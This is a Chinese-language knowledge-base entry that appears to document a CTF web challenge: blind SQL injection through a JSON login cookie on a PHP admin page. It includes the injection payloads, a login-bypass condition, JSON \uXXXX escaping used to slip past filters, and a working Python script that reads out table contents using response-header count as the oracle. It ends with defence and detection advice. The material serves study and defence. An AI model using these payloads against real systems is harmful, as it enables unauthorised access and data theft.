---
id: ctf-web-sqli-cookie-json-admin-user-header-count-blind
title: PHP 后台 Cookie login_data 的 JSON admin_user 直拼 SQL 盲注：mid(hex(group_concat())) 逐字符，响应头数量为 9 作布尔 oracle；\uXXXX 转义写 d、=、#
type: scenario
domain: ctf
path: ctf/web
technique: cookie-json-admin-user-sqli-header-count-blind
tags:
- ctf
- web
- php
- sqli
- blind
- cookie
- json
- oracle
- response-headers
- group-concat
cve: []
severity: medium
confidence: low
status: verified
created: '2026-12-19'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1401
  verified_at: '2026-12-20T01:19:48+08:00'
  notes: 已对照原文脚本核对；PoC 补齐 mi\u0064 转义；未复现。
url: /docs/ctf/web/ctf-web-sqli-cookie-json-admin-user-header-count-blind/
draft: false
kb_aliases:
- login_data cookie 注入 SQL
- admin_user JSON 盲注
- 响应头数量 9 布尔 oracle
- mid(hex(group_concat())) from 盲注
- cookie JSON 登录字段 拼接 SQL
- PHP 后台 响应头个数 盲注
---

## 一句话结论

PHP 后台 `/admin/index.php` 从 Cookie `login_data`（JSON：`{"admin_user": "...", "admin_pass": true}`，另带 `islogin=1`）取登录字段并直接拼进 SQL。在 `admin_user` 里注入 `admin'and((select(mid(hex(group_concat(列)),pos,1))from(表))='x')#` 就把 `admin_pass` 判断注释掉、只留条件；条件为真时登录分支成功，响应头数量为 9，可作布尔盲注 oracle 逐字符读出 `group_concat` 结果（十六进制）。SQL 片段里的 `\u0064`（d）、`\u003d`（=）、`\u0023`（#）以 JSON 的 `\uXXXX` 转义写在 cookie 原文里，服务端 JSON 解析后还原。

## 原理

- **JSON cookie 直接进 SQL**：应用把 cookie 里的 `login_data` 字符串 `json_decode` 后当作登录凭据，`admin_user` 原样拼进查询（如 `… where admin_user='$admin_user' and admin_pass='$admin_pass'`）；JSON 只是传输格式，不提供任何 SQL 防护。
- **闭合与注释**：`admin'` 闭合引号，`and (…)` 追加布尔条件，`#` 注释掉后面的查询部分（含 `admin_pass`）；当 admin_user 按 `admin` 处理时，条件为真即按管理员登录成功。
- **布尔盲注载荷**：`(select(mid(hex(group_concat(列)),pos,1))from(表))='x'`：`group_concat` 取出目标列全部行、`hex()` 转成 `0-9a-f` 字符串（避开 0x00/引号/二进制比较问题），`mid(...,pos,1)` 取第 pos 个字符与猜测字符比较。
- **oracle**：脚本 `c_len = len(res)`（`res = r.headers`），响应头个数为 9 判真、否则为假——真假条件下页面走不同分支（重定向/错误页等），HTTP 响应头数量随之不同。
- **JSON `\uXXXX` 转义**：`\u0064`=d、`\u003d`=`=`、`\u0023`=`#` 直接写在 cookie 文本里，服务端 JSON 解析后才还原成 `mid`/`=`/`#`；原文如此写法，推测用于绕过对 cookie 原文字符串的关键字/字符过滤（原文未贴后端源码）。
- **原文信息边界**：只有请求脚本与 payload，后端 SQL 拼接方式、过滤规则、响应判定细节均未给出，以上为按 payload 结构的合理还原（confidence 记 low）。

## 触发条件

- 后台登录从 Cookie 的 JSON 字段取用户名/密码并拼接 SQL，且 JSON 解析后才进入拼接（无参数化）；
- 未登录可设置任意 Cookie 并访问登录接口；
- 真/假条件下 HTTP 响应存在可观测差异（此处为响应头数量 9）；
- 表/列名可枚举（原文直接使用表 F1444g、列 F1a9，疑为脱敏后的实际名）。

## 利用步骤

1. 构造 cookie：`islogin=1; login_data={"admin_user":"admin'and((select(mid(hex(group_concat(F1a9)),1,1))from(F1444g))='x')#","admin_pass":true}`。
2. 请求 `/admin/index.php`，统计响应头数量：为 9 → 条件真，否则假。
3. \(pos\) 从 1 递增，在 `0123456789abcdef` 中枚举（或二分）猜测字符，拼出 `group_concat` 的十六进制。
4. dehex 得到目标列内容（表 F1444g 的 F1a9 列）→ 取出需要的凭据或 flag。
5. 若要正常登录后台，直接令条件恒真（如 `admin' and 1=1#` 加 `admin_pass:true`）即可。

## PoC

```python
import requests

COOKIE_TMPL = (
    "PHPSESSID=...; islogin=1; login_data="
    '{"admin_user":"admin\'and((select(mi\\u0064(hex(group_concat(F1a9)),%d,1))from(F1444g))\\u003d\'%s\')\\u0023",'
    '"admin_pass":true};'
)

def oracle(pos, ch):
    r = requests.get("http://<target>/admin/index.php",
                     headers={"Cookie": COOKIE_TMPL % (pos, ch)})
    return len(r.headers) == 9      # 真 -> 9 个响应头

out = ""
for pos in range(1, 200):
    for ch in "0123456789abcdef":
        if oracle(pos, ch):
            out += ch
            break
print(bytes.fromhex(out))
```

## 变体与关联

- **Cookie/请求头类 SQL 注入**：[[web-generic-sqli-http-header-injection]]、[[web-generic-sqli-dotnet-usercookie-json-hashtable-initpwd]]（.NET JSON cookie 拼 SQL）、[[web-generic-sqli-wp-fastest-cache-logged-in-cookie-cve-2023-6063]]。
- **JSON 解析后与原文失配**：[[web-python-waf-json-unicode-escape-bypass]]（JSON `\uXXXX` 转义绕前置 WAF 的同源思路）。
- **布尔盲注通用流程**：[[web-generic-sqli-boolean-blind-length-substr-intruder]]、[[web-generic-sqli-blind-log-pcap-response-length-recovery]]。
- **变体**：oracle 可换成状态码、重定向 Location、响应长度或 Set-Cookie 有无；`group_concat` 过长会被 `group_concat_max_len`（默认 1024）截断，可改用 `limit offset` 分段或 `substr` 分片。

## 检测与防御

- 登录查询参数化（预处理语句），Cookie 的 JSON 字段只当数据；
- 对 `login_data` 等 JSON cookie 做结构校验（admin_user 限定字母数字），不一致直接拒绝；
- 登录成功/失败返回一致的响应结构（头数量、状态码一致），避免布尔差异；
- 检测：cookie 中出现引号、`#`、`=` 等转义/注释符或 `select()` 子查询特征即告警。
